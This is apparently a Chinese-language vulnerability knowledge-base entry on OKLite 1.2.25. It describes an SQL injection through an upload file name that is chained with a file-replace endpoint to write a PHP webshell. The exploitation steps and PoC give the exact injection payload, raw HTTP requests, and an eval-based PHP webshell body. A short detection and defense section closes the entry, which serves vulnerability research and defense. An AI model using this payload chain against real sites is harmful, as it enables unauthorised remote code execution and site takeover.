---
id: web-generic-sqli-oklite-upload-filename-insert-replace-move-webshell
title: OKLite 1.2.25 前台上传文件名 INSERT 注入 + replace_f 文件替换写 PHP getshell
type: scenario
domain: web
path: web/generic/sqli
technique: oklite-upload-filename-insert-sqli-replace-file-move-webshell
tags:
- sqli
- php
- oklite
- cms
- insert
- filename
- file-upload
- replace
- webshell
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: OKLite 1.2.25（原文标题与复现版本）
verification:
  verified_by: V1257
  verified_at: '2026-12-14T15:50:40+08:00'
  notes: 已对照原文核对：前台 c=upload&f=save 的 $_FILES 原始文件名绕过全局 get() 过滤进入 insert_array 单引号拼接，构造 0x 十六进制路径的第二行 res 记录（filename=res/201910/05/shell.php），再以 oldid=返回id+1 调 replace_f 经 file->mv 落地 PHP，与原文代码及 Burp/数据库截图一致；affected_versions 按原文标题与复现版本标注 OKLite 1.2.25；原文无 CVE；未执行原文 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-oklite-upload-filename-insert-replace-move-webshell/
draft: false
kb_aliases:
- OKLite 1.2.25 SQL注入
- 上传文件名 INSERT 注入
- replace_f getshell
- res 表文件名注入
- oldid 文件替换
- 0x 十六进制路径注入
---

# 一句话结论

OKLite 1.2.25 前台图片上传把 `$_FILES` 中的原始文件名未经任何过滤写入 `res` 表：`insert_array()` 逐字段用单引号拼接值，文件名里的 `'` 可闭合字符串并向 `INSERT` 追加一条 `filename` 可控的附件记录（如 `res/201910/05/shell.php`）；随后用 `replace_f`（`oldid` 指向该记录）上传 PHP 内容，`file->mv()` 会把上传文件重命名/移动到注入的 `.php` 路径，形成前台 getshell。路径中的 `/` 用 `0x` 十六进制字面量绕过文件名限制。

# 原理

- **入口与过滤盲区**：前台 `index.php?c=upload&f=save` → `framework/www/upload_control.php::save_f` → `upload_base` → `framework/libs/upload.php::getfile/_upload`。全局 `get()` 会对 GET/POST/COOKIE 做 `addslashes` 与实体化，但文件名取自 `$_FILES[$input]["name"]`，完全绕过了 `get()`。`file_ext()` 只按后缀白名单（`png,jpg,gif,rar,zip`）校验，后缀本身无法绕过；但 `$tmpname` 原样参与 `title = str_replace(".".$ext, '', $tmpname)`，攻击者控制 `title` 值。
- **INSERT 拼接**：`res` 模型的 `save()` 调 `framework/engine/db/mysqli.php::insert_array()`，对每个字段执行 `$sql_val[] = "'".$value."'"`，不转义值内容，最终拼成 `INSERT INTO res (...) VALUES ('...')`。文件名里的 `'` 因此可闭合字符串、用 `),(` 追加第二行记录，控制该行的 `folder/name/ext/filename/addtime/title` 等字段。
- **为什么需要第二行**：正常上传记录的文件名是服务器随机串；注入的第二行把 `filename` 设为攻击者想要的最终路径（如 `res/201910/05/shell.php`），并让它的 `id` 为第一次上传返回 id + 1（MySQL 多行 INSERT 的 id 递增可预测），供下一步 `oldid` 引用。
- **斜杠限制**：文件名不能包含 `/`，payload 中路径部分用 MySQL 十六进制字面量 `0x...` 表示，如 `0x7265732f3230313931302f30352f` = `res/201910/05/`，`0x7265732f3230313931302f30352f7368656c6c2e706870` = `res/201910/05/shell.php`。
- **replace_f 落地**：`upload_control.php::replace_f` 取 `oldid`（int）→ 从 `res` 表取出记录 `$old_rs` → 上传新文件得到 `$rs` → `file->mv($rs["filename"], $old_rs["filename"])`。`mv()` 对目标不存在的情况会 `make($new,"file")` 建目录，再 `rename()`；于是刚上传的 PHP 内容被改名到注入的 `.php` 路径。后缀白名单只约束上传时的扩展名（用 jpg/png 即可通过），不约束 `mv` 的目标名。
- **成立前提**：站点开启游客上传（`upload_guest`），前台上传与替换接口可达；数据库为 MySQL 且支持多行 VALUES；`res/` 目录位于 Web 根下且 PHP 可解析（原文实测可访问生成的 shell.php）。

# 触发条件

- 目标为 OKLite 1.2.25（原文标题与复现版本）。
- 前台游客上传开启（`upload_guest` 为真），`c=upload&f=save` 与 `c=upload&f=replace` 可达。
- 数据库为 MySQL，`insert_array()` 拼接方式存在且多行 INSERT 自增 id 可预测。
- `res/` 附件目录在 Web 根下，Web 服务器解析其中的 `.php`。

# 利用步骤

1. 前台在线留言/上传处上传一张正常图片，抓包把 multipart 文件名改为注入 payload（后缀保留 `.jpg` 以通过白名单）：
   `1','pf3qm0js3gb2s5f33r7lf14vl3','30'),('1',0x7265732f3230313931302f30342f,'shell.jpg','jpg',0x7265732f3230313931302f30352f7368656c6c2e706870,'1570161575','abc`
2. 上传成功后响应返回第一行记录的 id 与保存路径；注入的第二行记录 id 为「返回 id + 1」，其 `filename` 即 `res/201910/05/shell.php`。
3. 再上传一次，把请求中的 `f=save` 改为 `f=replace` 并加 `oldid=<上一步 id+1>`，文件内容改为 PHP 木马（如 `<?php eval($_POST[1]);?>`）。
4. `replace_f` 把该文件 `mv` 到注入的 `res/201910/05/shell.php`；访问该路径即执行 PHP，getshell。
5. 变体：`title` 字段同样可注入，配合后台附件列表可造成存储型 XSS。

# PoC

```text
# 第一次上传：multipart 文件名（末尾 .jpg 用于通过后缀白名单，title 会去掉 .jpg）
1','pf3qm0js3gb2s5f33r7lf14vl3','30'),('1',0x7265732f3230313931302f30342f,'shell.jpg','jpg',0x7265732f3230313931302f30352f7368656c6c2e706870,'1570161575','abc.jpg
```

```http
POST /index.php?c=upload&f=save HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="upfile"; filename="<上面的 payload>"
Content-Type: image/jpeg

<正常图片字节>
------x--
```

```http
POST /index.php?c=upload&f=replace&oldid=<第一次返回 id + 1> HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="upfile"; filename="a.jpg"
Content-Type: image/jpeg

<?php eval($_POST[1]);?>
------x--
```

```text
# 访问写入的木马
GET /res/201910/05/shell.php HTTP/1.1
Host: target
```

# 变体与关联

- 变体：同系统的模块导入/插件解压 getshell（`c=module&f=import` 先解压后校验、`c=plugin&f=unzip` 插件 zip 解压到 plugins/），分别见 [[web-generic-file-upload-import-extract-before-validate-cache-webshell]] 与 [[web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell]]（后者为同类插件 zip 结构校验绕过模式）。
- 关联：[[web-generic-sqli-xinhu-uploaw-upload-filename-unauth-insert]]（另一产品的上传文件名 INSERT 注入，二阶利用点不同）。
- 关联：[[web-generic-sqli-mysql-outfile-filename-clause-injection]]（文件名进入 SQL 的同类注入面）。
- 关联：[[web-generic-file-upload-oklite-update-zip-unmatched-move-root-webshell]]（同 CMS 另一版本/另一条 zip getshell 链）。
- 边界：游客上传关闭、数据库为其他类型/无法多行插入、`res` 目录禁止 PHP 解析、或对 `$_FILES['name']` 做了 basename/字符过滤时，链失效或需另找写入点。

# 检测与防御

- 所有入库操作使用预处理语句/参数绑定；`insert_array()` 这类拼接封装必须对值做 `real_escape_string`，不能只加引号。
- 上传文件名只取 `basename` 并做字符白名单，`title` 不直接使用原始文件名；替换/移动文件时对目标路径做目录白名单与扩展名校验（不能只校验上传时的扩展名）。
- 关闭不必要的游客上传；`res/` 等附件目录禁止 PHP 解析（`php_admin_flag engine off`/Nginx location 拒绝）。
- 检测：`res` 表出现 `filename` 含 `0x`、引号或异常路径的记录；multipart 文件名包含 `'`、`),(`、`0x` 等注入特征；`replace` 接口 `oldid` 与近期上传 id 关联且目标为 `.php`；附件目录出现 PHP 文件被访问。
